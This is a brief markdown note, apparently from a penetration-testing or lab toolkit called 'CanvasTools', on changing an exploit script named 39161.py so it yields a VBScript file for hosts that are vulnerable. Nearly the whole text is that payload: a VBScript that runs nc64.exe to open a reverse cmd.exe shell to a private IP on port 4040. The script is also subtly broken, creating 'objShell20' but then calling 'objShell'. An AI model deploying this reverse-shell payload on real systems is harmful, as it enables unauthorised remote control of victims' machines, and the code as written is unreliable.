# # CanvasTools
## # **39161.py**

### Updates to 39161.py to yield below script.vbs for execution on hosts vulnerable:
### type script.vbs
----
Set objShell20= CreateObject("WScript.Shell")
objShell.Exec("C:\Users\Public\nc64.exe -d 10.6.26.69 4040 -e cmd.exe")
----
